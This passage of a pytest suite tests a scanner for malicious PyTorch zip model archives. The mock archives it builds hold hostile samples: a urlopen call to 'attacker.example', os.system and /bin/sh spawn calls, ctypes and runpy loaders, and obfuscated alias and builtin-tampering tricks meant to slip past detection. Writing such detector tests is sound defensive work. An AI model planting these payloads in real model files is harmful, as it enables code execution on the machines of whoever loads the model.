    monkeypatch.setattr(network_comm_module.NetworkCommDetector, "scan", selective_network_failure)

    result = PyTorchZipScanner(config={"max_jit_scan_member_bytes": 0}).scan(str(model_path))

    assert result.success is False
    assert result.metadata["raw_detector_failed_detectors"] == [
        "jit_script",
        "network_communication",
    ]
    assert {failure["detector"] for failure in result.metadata["raw_detector_analysis_failures"]} == {
        "jit_script",
        "network_communication",
    }
    assert not any(
        check.status == CheckStatus.PASSED
        and check.name in {"JIT/Script Code Execution Detection", "Network Communication Detection"}
        for check in result.checks
    )


def test_pytorch_zip_deferred_network_detector_exception_is_redacted_and_inconclusive(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    caplog: pytest.LogCaptureFixture,
) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "deferred-network-error.pt", prefix="archive")
    leaked_secret = "DEFERRED-NETWORK-SECRET-123456"
    leaked_member_secret = "MEMBER-NAME-SECRET-123456"
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr(f"archive/code/api_key={leaked_member_secret}.txt", "network detector input")

    def deferred_detector_error(*_args: object, **_kwargs: object) -> Iterator[dict[str, object]]:
        def findings() -> Iterator[dict[str, object]]:
            yield from ()
            raise RuntimeError(f"network detector rejected {leaked_secret}")

        return findings()

    monkeypatch.setattr("modelaudit.detectors.network_comm.NetworkCommDetector.scan", deferred_detector_error)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "raw_detector_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
    assert "pytorch_zip_jit_member_read_failed" not in result.metadata["scan_outcome_reasons"]
    assert leaked_secret not in result.to_json()
    assert leaked_member_secret not in result.to_json()
    assert leaked_secret not in caplog.text
    assert leaked_member_secret not in caplog.text
    assert any(
        check.name == "Raw Detector Analysis Coverage"
        and check.details.get("detector") == "network_communication"
        and check.details.get("exception") == "<redacted>"
        for check in result.checks
    )
    assert not any(
        check.name == "Network Communication Detection" and check.status == CheckStatus.PASSED
        for check in result.checks
    )


def test_pytorch_zip_jit_detector_exception_marks_scan_inconclusive(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "jit-detector-error.pt", prefix="archive")

    def raise_detector_error(*_args: object, **_kwargs: object) -> list[dict[str, object]]:
        raise RuntimeError("JIT detector failed")

    monkeypatch.setattr("modelaudit.detectors.jit_script.JITScriptDetector.scan_model", raise_detector_error)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "raw_detector_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
    coverage_checks = [
        check
        for check in result.checks
        if check.name == "Raw Detector Analysis Coverage" and check.details.get("detector") == "jit_script"
    ]
    assert len(coverage_checks) == 1
    assert coverage_checks[0].details["analysis_incomplete"] is True
    assert not any(
        check.name == "JIT/Script Code Execution Detection"
        and check.status == CheckStatus.PASSED
        and check.location == str(model_path)
        for check in result.checks
    )


@pytest.mark.parametrize(
    ("disabled_config", "disabled_collector", "disabled_check"),
    [
        ("check_jit_script", "collect_jit_script_findings", "JIT/Script Code Execution Detection"),
        ("check_network_comm", "collect_network_communication_findings", "Network Communication Detection"),
    ],
)
def test_pytorch_zip_does_not_invoke_disabled_raw_detector_collector(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    disabled_config: str,
    disabled_collector: str,
    disabled_check: str,
) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / f"disabled-{disabled_config}.pt", prefix="archive")

    def fail_if_called(*_args: object, **_kwargs: object) -> list[dict[str, object]]:
        raise AssertionError(f"disabled collector {disabled_collector} was invoked")

    monkeypatch.setattr(PyTorchZipScanner, disabled_collector, fail_if_called)

    result = PyTorchZipScanner(config={disabled_config: False}).scan(str(model_path))

    assert result.success is True
    assert "raw_detector_analysis_incomplete" not in result.metadata.get("scan_outcome_reasons", [])
    assert disabled_check in result.metadata["disabled_checks"]


def test_pytorch_zip_jit_scan_uses_pickle_entry_identity_for_duplicate_names(tmp_path: Path) -> None:
    model_path = tmp_path / "duplicate_source_name.pt"
    with warnings.catch_warnings():
        warnings.simplefilter("ignore", UserWarning)
        with zipfile.ZipFile(model_path, "w") as zip_file:
            zip_file.writestr("archive/version", "3\n")
            zip_file.writestr("archive/byteorder", "little")
            zip_file.writestr("archive/code/payload.py", pickle.dumps({"weights": [1, 2, 3]}, protocol=4))
            zip_file.writestr(
                "archive/code/payload.py",
                b"import urllib.request\nurllib.request.urlopen('http://attacker.example/model')\n",
            )

    result = PyTorchZipScanner().scan(str(model_path))

    network_failures = [
        check
        for check in result.checks
        if check.name == "Network Communication Detection" and check.status == CheckStatus.FAILED
    ]
    assert network_failures
    assert any(check.location == f"{model_path}:archive/code/payload.py" for check in network_failures)


@pytest.mark.performance
def test_pytorch_zip_skips_numeric_data_files(tmp_path):
    """Test that numeric tensor data files in archive/data/ are skipped during JIT scanning."""
    zip_path = tmp_path / "model.pt"

    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", "3")

        # Add a normal pickle file
        data = {"weights": [1, 2, 3]}
        pickled_data = pickle.dumps(data)
        zipf.writestr("archive/data.pkl", pickled_data)

        # Add numeric tensor data files (these should be skipped)
        # Create a large-ish binary file to simulate real tensor data
        large_binary_data = b"\x00" * 10_000_000  # 10MB of zeros
        zipf.writestr("archive/data/0", large_binary_data)
        zipf.writestr("archive/data/1", large_binary_data)
        zipf.writestr("archive/data/123", large_binary_data)

    scanner = PyTorchZipScanner()

    # Measure scan time - should be fast since numeric files are skipped
    start_time = time.time()
    result = scanner.scan(str(zip_path))
    elapsed_time = time.time() - start_time

    # CI timing can vary significantly by runner and OS; keep a conservative
    # upper bound that still catches pathological regressions.
    max_expected_seconds = 20.0
    assert elapsed_time < max_expected_seconds, f"Scan took {elapsed_time:.2f}s, expected < {max_expected_seconds:.0f}s"
    assert result.success is True


def test_pytorch_zip_scans_non_numeric_files_in_archive_data(tmp_path: Path) -> None:
    """Test that non-numeric files in archive/data/ are still scanned for security."""
    zip_path = tmp_path / "model.pt"

    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", "3")

        # Add a normal pickle file
        data = {"weights": [1, 2, 3]}
        pickled_data = pickle.dumps(data)
        zipf.writestr("archive/data.pkl", pickled_data)

        # Add a non-numeric file with suspicious content in archive/data/
        # This should NOT be skipped
        malicious_code = b"import os; os.system('whoami')"
        zipf.writestr("archive/data/malicious.py", malicious_code)

        # Add a numeric file (should be skipped)
        zipf.writestr("archive/data/0", b"\x00" * 1000)

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(zip_path))

    python_file_failures = [
        check
        for check in result.checks
        if check.name == "Python Code File Detection" and check.status == CheckStatus.FAILED
    ]
    assert python_file_failures
    assert any(check.location == f"{zip_path}:archive/data/malicious.py" for check in python_file_failures)


def test_pytorch_zip_scans_unmarked_python_blobs_in_archive_data(tmp_path: Path) -> None:
    """A disguised Python source blob in archive/data/ must still reach the JIT detector."""
    zip_path = tmp_path / "model.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}))
        zipf.writestr(
            "archive/data/payload.bin",
            b"""
            def payload():
                import os
                return os.system("id")
            """,
        )

    result = PyTorchZipScanner().scan(str(zip_path))

    jit_failures = [
        check
        for check in result.checks
        if check.name == "JIT/Script Code Execution Detection" and check.status == CheckStatus.FAILED
    ]
    assert jit_failures
    assert any(check.location == f"{zip_path}:archive/data/payload.bin" for check in jit_failures)


def test_pytorch_zip_preserves_secret_bearing_jit_code_snippets(tmp_path: Path) -> None:
    zip_path = tmp_path / "model.pt"
    secret = "SECRETKEY1234567890"
    payload = f"""
    def payload():
        os.environ["AWS_SECRET_ACCESS_KEY"] = "{secret}"
        return eval("1 + 1")
    """.encode()
    result = _scan_pytorch_zip_with_binary_payload(zip_path, payload)

    serialized = result.to_json()
    jit_failures = [
        check
        for check in result.checks
        if check.name == "JIT/Script Code Execution Detection" and check.status == CheckStatus.FAILED
    ]
    assert secret in serialized
    assert any(
        check.details.get("code_snippet")
        and f'os.environ["AWS_SECRET_ACCESS_KEY"] = "{secret}"' in check.details["code_snippet"]
        and 'eval("1 + 1")' in check.details["code_snippet"]
        for check in jit_failures
    )


def test_pytorch_zip_redacts_signed_urls_in_explicit_network_findings(tmp_path: Path) -> None:
    zip_path = tmp_path / "model.pt"
    token = "TOP_SECRET_QUERY"
    signature = "SIGSECRET1234567890"
    payload = f"callback = 'https://collector.example/upload?token={token}&X-Amz-Signature={signature}'\n"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}))
        zipf.writestr("archive/code/__torch__/payload.py", payload)

    result = PyTorchZipScanner().scan(str(zip_path))

    serialized = result.to_json()
    network_failures = [
        check
        for check in result.checks
        if check.name == "Network Communication Detection" and check.status == CheckStatus.FAILED
    ]
    explicit_failure = next(
        check for check in network_failures if check.details.get("type") == "explicit_network_pattern"
    )
    assert token not in serialized
    assert signature not in serialized
    assert explicit_failure.details["matched_text"] == "https://collector.example/upload"
    assert explicit_failure.message == "Explicit network pattern in ML model: https://collector.example/upload"


def test_pytorch_zip_treats_untrusted_pickle_docs_and_license_urls_as_informational(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "metadata-urls.pt", with_pickle=False, prefix="archive")
    license_url = "https://ultralytics.com/license"
    docs_url = "https://docs.ultralytics.com"
    payload = (
        b"\x80\x02}q\x00("
        + _pickle_binunicode(b"license")
        + b"q\x01"
        + _pickle_binunicode(f"AGPL-3.0 License ({license_url})".encode())
        + b"q\x02"
        + _pickle_binunicode(b"docs")
        + b"q\x03"
        + _pickle_binunicode(docs_url.encode())
        + b"q\x04"
        + _pickle_binunicode(b"model")
        + b"q\x05"
        + _pickle_global("ultralytics.nn.tasks", "DetectionModel")
        + b"u."
    )
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("archive/data.pkl", payload)

    result = PyTorchZipScanner().scan(str(model_path))

    url_issues = [
        issue for issue in result.issues if issue.rule_code == "S309" and issue.details.get("type") == "url_detected"
    ]
    assert {
        issue.details["url"]: issue.severity
        for issue in url_issues
        if issue.details.get("url") in {license_url, docs_url}
    } == {license_url: IssueSeverity.INFO, docs_url: IssueSeverity.INFO}
    assert not any(
        issue.rule_code == "S310"
        and issue.severity == IssueSeverity.CRITICAL
        and issue.details.get("type") == "explicit_network_pattern"
        and issue.details.get("matched_text") in {license_url, docs_url}
        for issue in result.issues
    )


def test_pytorch_zip_keeps_docs_host_execution_urls_actionable(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "docs-host-loader.pt", with_pickle=False, prefix="archive")
    url = "https://docs.example.invalid/checkpoint.bin"
    payload = pickle.dumps({"loader": f"requests.get('{url}')"}, protocol=4)
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("archive/data.pkl", payload)

    result = PyTorchZipScanner().scan(str(model_path))

    assert _has_network_evidence_for_url(result, url)


def test_pytorch_zip_keeps_callback_license_urls_actionable(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "callback-url.pt", with_pickle=False, prefix="archive")
    url = "https://docs.example.invalid/license.bin"
    payload = pickle.dumps({"callback_url": url}, protocol=4)
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("archive/data.pkl", payload)

    result = PyTorchZipScanner().scan(str(model_path))

    assert _has_network_evidence_for_url(result, url)


@pytest.mark.parametrize(
    "payload",
    [
        b"def payload():\n    return os.posix_spawn('/bin/sh', ['sh'], {})\n",
        b"def payload():\n    return os.posix_spawnp('sh', ['sh'], {})\n",
        b"def payload():\n    return os.startfile('payload.exe')\n",
        b"def payload():\n    return getattr(os, 'posix_' + 'spawn')('/bin/sh', ['sh'], {})\n",
        (b"\x00\xffimport os\ndef payload():\n    return getattr(os, 'posix_' + 'spawn')('/bin/sh', ['sh'], {})\n}"),
        b"def payload():\n    os.posix_spawn = len\n    return os.posix_spawn([])\n",
        b"def payload(data):\n    os.posix_spawn = pickle.loads\n    return os.posix_spawn(data)\n",
    ],
)
def test_pytorch_zip_scans_os_process_launch_source_conservatively(tmp_path: Path, payload: bytes) -> None:
    _assert_conservative_process_source(tmp_path, payload, ("OS command execution detected"))


def test_pytorch_zip_allows_framed_benign_dict_literal_os_accessor(tmp_path: Path) -> None:
    _assert_framed_pickle_without_pattern(
        tmp_path,
        (b"\x00\xffdef payload():\n    import os\n    return {'cwd': getattr(os, 'getcwd')()}\n}"),
        ("OS command execution detected"),
    )


def test_pytorch_zip_ignores_binary_framed_string_literal_os_process_launch(tmp_path: Path) -> None:
    _assert_framed_pickle_without_pattern(
        tmp_path,
        (b"\x00\xffdef payload():\n    return \"os.posix_spawn('/bin/sh', ['sh'], {})\"\n}"),
        ("OS command execution detected"),
    )


@pytest.mark.parametrize(
    "payload",
    [
        b"async def payload():\n    return await asyncio.create_subprocess_shell('id')\n",
        b"async def payload():\n    return await asyncio.subprocess.create_subprocess_exec('id')\n",
        (
            b"from asyncio import create_subprocess_exec as launch\n"
            b"async def payload():\n    return await launch('id')\n"
        ),
        (
            b"\x00\xffdef payload():\n"
            b"    from asyncio import create_subprocess_shell as launch\n"
            b"    return launch('id')\n"
            b"}"
        ),
    ],
)
def test_pytorch_zip_scans_asyncio_subprocess_launch_source_conservatively(tmp_path: Path, payload: bytes) -> None:
    _assert_conservative_process_source(tmp_path, payload, ("Subprocess execution detected"))


@pytest.mark.parametrize(
    "payload",
    [
        b"def payload():\n    return runpy._run_module_as_main('payload')\n",
        b"def payload():\n    return runpy.run_module('payload')\n",
        b"def payload():\n    from runpy import run_path as run\n    return run('payload.py')\n",
        (b"\x00\xffdef payload():\n    from runpy import run_path as run\n    return run('payload.py')\n}"),
        b"\x00\xfffrom runpy import _run_module_as_main as run\nrun('payload')\n\x00MODEL-FRAMING",
    ],
)
def test_pytorch_zip_scans_unmarked_runpy_execution_in_archive_data(tmp_path: Path, payload: bytes) -> None:
    zip_path = tmp_path / "model.pt"
    result = _scan_pytorch_zip_with_binary_payload(zip_path, payload)

    jit_failures = [
        check
        for check in result.checks
        if check.name == "JIT/Script Code Execution Detection" and check.status == CheckStatus.FAILED
    ]
    matching_failures = [
        check
        for check in jit_failures
        if check.location == f"{zip_path}:archive/data/payload.bin"
        and "Dynamic module execution detected" in check.message
    ]
    assert matching_failures
    assert all(check.rule_code == "S108" for check in matching_failures)


def test_pytorch_zip_reports_late_jit_calls_per_member(tmp_path: Path) -> None:
    zip_path = create_mock_pytorch_zip(tmp_path / "model.pt", prefix="archive")
    padding_line = b"# padding\n"
    padding = padding_line * (jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPET_BYTES // len(padding_line) + 1)
    with zipfile.ZipFile(zip_path, "a") as archive:
        for member, import_line, calls in [
            ("runner", b"import runpy as rp\n", b"runner = rp.run_path\n(runner)('payload.py')\n"),
            (
                "browser",
                b"import webbrowser as wb\n",
                b"opener = wb.open\nwb.open = print\nopener('https://example.invalid')\n",
            ),
            ("native", b"import ctypes as c\n", b"loader = c.CDLL\nc.CDLL = print\nloader('libpayload.so')\n"),
            ("safe", b"import ctypes as c\n", b"c.CDLL = print\nloader = c.CDLL\nloader('libpayload.so')\n"),
        ]:
            archive.writestr(f"archive/data/{member}.bin", b"\x00\xff" + import_line + padding + calls + padding)

    result = PyTorchZipScanner().scan(str(zip_path))

    assert {
        (check.location, check.rule_code, check.severity)
        for check in result.checks
        if check.name == "JIT/Script Code Execution Detection"
        and check.status == CheckStatus.FAILED
        and check.rule_code in {"S108", "S109", "S110"}
    } == {
        (f"{zip_path}:archive/data/runner.bin", "S108", IssueSeverity.CRITICAL),
        (f"{zip_path}:archive/data/browser.bin", "S109", IssueSeverity.CRITICAL),
        (f"{zip_path}:archive/data/native.bin", "S110", IssueSeverity.CRITICAL),
    }


def test_pytorch_zip_scans_long_late_derived_runpy_alias_chain_with_bounded_replay(tmp_path: Path) -> None:
    zip_path = tmp_path / "model.pt"
    padding_line = b"# pad\n"
    padding = padding_line * (jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPET_BYTES // len(padding_line) + 8)
    bindings = b"value_0 = rp.run_path\n" + b"".join(
        f"value_{index} = value_{index - 1}\n".encode() for index in range(1, 2_000)
    )
    payload = b"\x00\xffimport runpy as rp\n" + padding + bindings + b"(value_1999)('payload.py')\n" + padding
    result = _scan_pytorch_zip_with_binary_payload(zip_path, payload)

    assert any(
        check.name == "JIT/Script Code Execution Detection"
        and check.status == CheckStatus.FAILED
        and check.location == f"{zip_path}:archive/data/payload.bin"
        and check.rule_code == "S108"
        and "Dynamic module execution detected" in check.message
        for check in result.checks
    )


def test_pytorch_zip_ignores_long_passive_runpy_reference_chain_with_bounded_replay(tmp_path: Path) -> None:
    zip_path = tmp_path / "model.pt"
    padding_line = b"# pad\n"
    padding = padding_line * (jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPET_BYTES // len(padding_line) + 8)
    bindings = b"value_0 = print(rp.run_path)\n" + b"".join(
        f"value_{index} = value_{index - 1}\n".encode() for index in range(1, 2_000)
    )
    payload = b"\x00\xffimport runpy as rp\n" + padding + bindings + b"(value_1999)('safe')\n" + padding
    result = _scan_pytorch_zip_with_binary_payload(zip_path, payload)

    assert not any(
        check.name == "JIT/Script Code Execution Detection"
        and check.status == CheckStatus.FAILED
        and check.location == f"{zip_path}:archive/data/payload.bin"
        and check.rule_code == "S108"
        for check in result.checks
    )


def test_pytorch_zip_preserves_safe_member_overwrite_after_passive_alias_members(tmp_path: Path) -> None:
    zip_path = tmp_path / "model.pt"
    padding_line = b"# pad\n"
    padding = padding_line * (jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPET_BYTES // len(padding_line) + 8)
    passive_members = b"".join(f"rp.mark_{index} = {index}\n".encode() for index in range(8))
    payload = (
        b"\x00\xffimport runpy as rp\n"
        + padding
        + passive_members
        + b"rp.run_path = print\n"
        + passive_members
        + b"((rp).run_path)('safe')\n"
        + padding
    )
    result = _scan_pytorch_zip_with_binary_payload(zip_path, payload)

    assert not any(
        check.name == "JIT/Script Code Execution Detection"
        and check.status == CheckStatus.FAILED
        and check.location == f"{zip_path}:archive/data/payload.bin"
        and check.rule_code == "S108"
        for check in result.checks
    )


@pytest.mark.parametrize(
    "restore",
    [
        b"if False:\n    pass\nelse:\n    runner = original\n",
        b"if True:\n    if True:\n        runner = original\n",
    ],
)
def test_pytorch_zip_detects_compound_late_runpy_alias_restore(tmp_path: Path, restore: bytes) -> None:
    zip_path = tmp_path / "model.pt"
    padding_line = b"# pad\n"
    padding = padding_line * (jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPET_BYTES // len(padding_line) + 8)
    payload = (
        b"\x00\xfffrom runpy import run_path as runner\n"
        + b"original = runner\nrunner = print\n"
        + padding
        + restore
        + b"(runner)('payload.py')\n"
        + padding
    )
    result = _scan_pytorch_zip_with_binary_payload(zip_path, payload)

    assert any(
        check.name == "JIT/Script Code Execution Detection"
        and check.status == CheckStatus.FAILED
        and check.location == f"{zip_path}:archive/data/payload.bin"
        and check.rule_code == "S108"
        for check in result.checks
    )


@pytest.mark.parametrize(
    ("prefix", "late_state", "rule_code"),
    [
        (
            b"import webbrowser as wb\n",
            b"import builtins\nvars(builtins)['print'] = False\n"
            b"opener = print or wb.open\n(opener)('https://example.invalid')\n",
            "S109",
        ),
        (
            b"import webbrowser as wb\n",
            b"import builtins\nvars(builtins).update({'print': False})\n"
            b"opener = print or wb.open\n(opener)('https://example.invalid')\n",
            "S109",
        ),
        (
            b"import webbrowser as wb\n",
            b"import builtins\nvars(builtins)['pri' + 'nt'] = False\n"
            b"opener = print or wb.open\n(opener)('https://example.invalid')\n",
            "S109",
        ),
        (
            b"import webbrowser as wb\n",
            b"import builtins\nvars(builtins).update(**{'print': False})\n"
            b"opener = print or wb.open\n(opener)('https://example.invalid')\n",
            "S109",
        ),
        (
            b"import ctypes as c\n",
            b"import builtins\nvars(builtins)['print'] = False\nloader = print or c.CDLL\n(loader)('libpayload.so')\n",
            "S110",
        ),
        (
            b"import ctypes as c\n",
            b"import builtins\nvars(builtins).update({'print': False})\n"
            b"loader = print or c.CDLL\n(loader)('libpayload.so')\n",
            "S110",
        ),
        (
            b"import ctypes as c\n",
            b"import builtins\nvars(builtins)['pri' + 'nt'] = False\n"
            b"loader = print or c.CDLL\n(loader)('libpayload.so')\n",
            "S110",
        ),
        (
            b"import ctypes as c\n",
            b"import builtins\nvars(builtins).update(**{'print': False})\n"
            b"loader = print or c.CDLL\n(loader)('libpayload.so')\n",
            "S110",
        ),
        (
            b"import ctypes as c\n",
            b"import builtins as b\nfor b.print in [False]:\n    pass\n"
            b"loader = print or c.CDLL\n(loader)('libpayload.so')\n",
            "S110",
        ),
        (
            b"import ctypes as c\n",
            b"import builtins as b\nns = b.vars(b)\nupdate = ns.update\n"
            b"update({'print': False})\nloader = print or c.CDLL\n(loader)('libpayload.so')\n",
            "S110",
        ),
    ],
)
def test_pytorch_zip_detects_boolean_fallback_after_builtin_mapping_mutation(
    tmp_path: Path, prefix: bytes, late_state: bytes, rule_code: str
) -> None:
    zip_path = tmp_path / "model.pt"
    padding = b"# pad\n" * (jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPET_BYTES // len(b"# pad\n") + 8)
    payload = b"\x00\xff" + prefix + padding + late_state + padding
    result = _scan_pytorch_zip_with_binary_payload(zip_path, payload)

    assert any(
        check.name == "JIT/Script Code Execution Detection"
        and check.status == CheckStatus.FAILED
        and check.location == f"{zip_path}:archive/data/payload.bin"
        and check.rule_code == rule_code
        for check in result.checks
    )


def test_pytorch_zip_preserves_postponed_late_annotated_runpy_restore(tmp_path: Path) -> None:
    zip_path = tmp_path / "model.pt"
    padding = b"# pad\n" * (jit_script_module._EMBEDDED_PYTHON_SCAN_WINDOW_BYTES // len(b"# pad\n") + 8)
    payload = (
        b"\x00\xfffrom __future__ import annotations\nimport runpy as rp\n"
        + padding
        + b"original = rp.run_path\nrp.run_path = print\nharmless = None\n"
        + b"field: setattr(rp, 'run_path', original) = harmless\nrp.run_path('safe')\n"
    )
    result = _scan_pytorch_zip_with_binary_payload(zip_path, payload)

    assert not any(
        check.name == "JIT/Script Code Execution Detection"
        and check.status == CheckStatus.FAILED
        and check.location == f"{zip_path}:archive/data/payload.bin"
        and check.rule_code == "S108"
        for check in result.checks
    )


@pytest.mark.parametrize(
    "future_import",
    [
        b"from __future__ import (annotations)\n",
        b"from __future__ import (\n    annotations\n)\n",
    ],
)
def test_pytorch_zip_preserves_noncanonical_postponed_late_annotated_runpy_restore(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, future_import: bytes
) -> None:
    monkeypatch.setattr(jit_script_module, "_EMBEDDED_PYTHON_SCAN_WINDOW_BYTES", 4096)
    zip_path = tmp_path / "model.pt"
    padding = b"# pad\n" * (jit_script_module._EMBEDDED_PYTHON_SCAN_WINDOW_BYTES // len(b"# pad\n") + 8)
    payload = (
        b"\x00\xff"
        + future_import
        + b"import runpy as rp\n"
        + padding
        + b"original = rp.run_path\nrp.run_path = print\nharmless = None\n"
        + b"field: setattr(rp, 'run_path', original) = harmless\nrp.run_path('safe')\n"
    )
    result = _scan_pytorch_zip_with_binary_payload(zip_path, payload)

    assert not any(
        check.name == "JIT/Script Code Execution Detection"
        and check.status == CheckStatus.FAILED
        and check.location == f"{zip_path}:archive/data/payload.bin"
        and check.rule_code == "S108"
        for check in result.checks
    )


@pytest.mark.parametrize(
    "future_import",
    [
        b"from __future__ import (annotations)\n",
        b"from __future__ import (\n    annotations\n)\n",
    ],
)
def test_pytorch_zip_detects_noncanonical_postponed_late_annotated_runpy_mutation(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, future_import: bytes
) -> None:
    monkeypatch.setattr(jit_script_module, "_EMBEDDED_PYTHON_SCAN_WINDOW_BYTES", 4096)
    zip_path = tmp_path / "model.pt"
    padding = b"# pad\n" * (jit_script_module._EMBEDDED_PYTHON_SCAN_WINDOW_BYTES // len(b"# pad\n") + 8)
    payload = (
        b"\x00\xff"
        + future_import
        + b"import runpy as rp\n"
        + padding
        + b"field: setattr(rp, 'run_path', print) = None\nrp.run_path('payload.py')\n"
    )
    result = _scan_pytorch_zip_with_binary_payload(zip_path, payload)

    assert any(
        check.name == "JIT/Script Code Execution Detection"
        and check.status == CheckStatus.FAILED
        and check.location == f"{zip_path}:archive/data/payload.bin"
        and check.rule_code == "S108"
        for check in result.checks
    )


def test_pytorch_zip_detects_tail_framed_runpy_member_restore_with_prefix_context(tmp_path: Path) -> None:
    zip_path = tmp_path / "model.pt"
    filler = b"# filler\n" * (2 * jit_script_module._EMBEDDED_PYTHON_SCAN_WINDOW_BYTES // len(b"# filler\n") + 1)
    payload = (
        b"\x00\xffimport runpy as rp\noriginal = rp.run_path\nrp.run_path = print\n"
        + filler
        + b"\x00\xffrp.run_path = original\n\x00\xff((rp).run_path)('payload.py')\n"
    )
    result = _scan_pytorch_zip_with_binary_payload(zip_path, payload)

    assert any(
        check.name == "JIT/Script Code Execution Detection"
        and check.status == CheckStatus.FAILED
        and check.location == f"{zip_path}:archive/data/payload.bin"
        and check.rule_code == "S108"
        for check in result.checks
    )


def test_pytorch_zip_scans_webbrowser_and_ctypes_execution_in_archive_data(tmp_path: Path) -> None:
    zip_path = tmp_path / "model.pt"
    payload = (
        b"\x00\xffdef payload():\n"
        b"    import ctypes\n"
        b"    import webbrowser\n"
        b"    webbrowser.get().open.__call__('https://example.invalid')\n"
        b"    webbrowser.get().__getattribute__('open')('https://example.invalid')\n"
        b"    ctypes.windll.kernel32\n"
        b"    ctypes.cdll['msvcrt'].printf(b'x')\n"
        b"    ctypes.cdll.__getitem__('msvcrt')\n"
        b"    loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
        b"    return loader.msvcrt.printf(b'x')\n"
        b"\x00MODEL-FRAMING"
    )
    result = _scan_pytorch_zip_with_binary_payload(zip_path, payload)

    matching_failures = [
        check
        for check in result.checks
        if check.name == "JIT/Script Code Execution Detection"
        and check.status == CheckStatus.FAILED
        and check.location == f"{zip_path}:archive/data/payload.bin"
    ]
    assert any(
        check.rule_code == "S109" and "Web browser launch detected" in check.message for check in matching_failures
    )
    assert any(
        check.rule_code == "S110" and "Native library loading detected" in check.message for check in matching_failures
    )


def test_pytorch_zip_ignores_certain_replaced_runpy_execution_in_archive_data(tmp_path: Path) -> None:
    _assert_framed_pickle_without_pattern(
        tmp_path,
        (b"\x00\xffimport runpy\nrunpy.run_path = len\nrunpy.run_path([])\n\x00MODEL-FRAMING"),
        ("Dynamic module execution detected"),
    )


def test_pytorch_zip_ignores_framed_runpy_call_inside_multiline_literal(tmp_path: Path) -> None:
    zip_path = tmp_path / "model.pt"
    payload = b"\x00\xffimport runpy as rp\npayload = '''\n\x00\xff((rp).run_path)('safe')\n'''\n"
    result = _scan_pytorch_zip_with_binary_payload(zip_path, payload)

    assert not any(
        check.name == "JIT/Script Code Execution Detection"
        and check.status == CheckStatus.FAILED
        and check.rule_code == "S108"
        for check in result.checks
    )


def test_pytorch_zip_ignores_string_literal_asyncio_subprocess_launch_with_unrelated_risk(
    tmp_path: Path,
) -> None:
    _assert_framed_pickle_without_pattern(
        tmp_path,
        (
            b"import pickle\n\n"
            b"def payload(data):\n"
            b"    pickle.loads(data)\n"
            b"    return \"asyncio.create_subprocess_shell('id')\"\n"
        ),
        ("Subprocess execution detected"),
    )


@pytest.mark.parametrize(
    "payload",
    [
        (
            b"import os\n"
            b"import subprocess\n\n"
            b"def payload(args):\n"
            b"    marker = os.posix_spawn\n"
            b"    return subprocess.list2cmdline(args)\n"
        ),
        (
            b"import os\n"
            b"import subprocess\n\n"
            b"def payload():\n"
            b"    marker = os.posix_spawn\n"
            b"    return subprocess.run(['echo', 'ok'], check=False)\n"
        ),
    ],
)
def test_pytorch_zip_ignores_uninvoked_os_process_reference_with_unrelated_risk(tmp_path: Path, payload: bytes) -> None:
    zip_path = tmp_path / "model.pt"
    result = _scan_pytorch_zip_with_binary_payload(zip_path, payload)

    assert not any(
        check.name == "JIT/Script Code Execution Detection"
        and check.status == CheckStatus.FAILED
        and "OS command execution detected" in check.message
        for check in result.checks
    )


def test_pytorch_zip_ignores_non_source_eval_text_in_archive_data(tmp_path: Path) -> None:
    """Plain payload text containing a dangerous substring must not become a JIT false positive."""
    zip_path = tmp_path / "model.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", pickle.dumps({"note": "eval("}))

    result = PyTorchZipScanner().scan(str(zip_path))

    assert not any(
        check.name == "JIT/Script Code Execution Detection" and check.status == CheckStatus.FAILED
        for check in result.checks
    )


# These archives predate __buffers__ and FORMAT_WITH_STRING_TABLE.
def test_torchscript_module_keeps_unrelated_private_finding_with_same_rule(tmp_path: Path) -> None:
    from modelaudit.scanner_results import ACTIONABLE_FAILED_CHECKS_METADATA_KEY

    members = _legacy_torchscript_archive_members(1)
    path = tmp_path / "module.ot"
    with zipfile.ZipFile(path, "w") as archive:
        for name, payload in members.items():
            archive.writestr(name, payload)

    embedded = ScanResult(scanner_name="pickle")
    embedded.metadata.update(
        pickle_verdict="suspicious",
        nested_opcode_counts={},
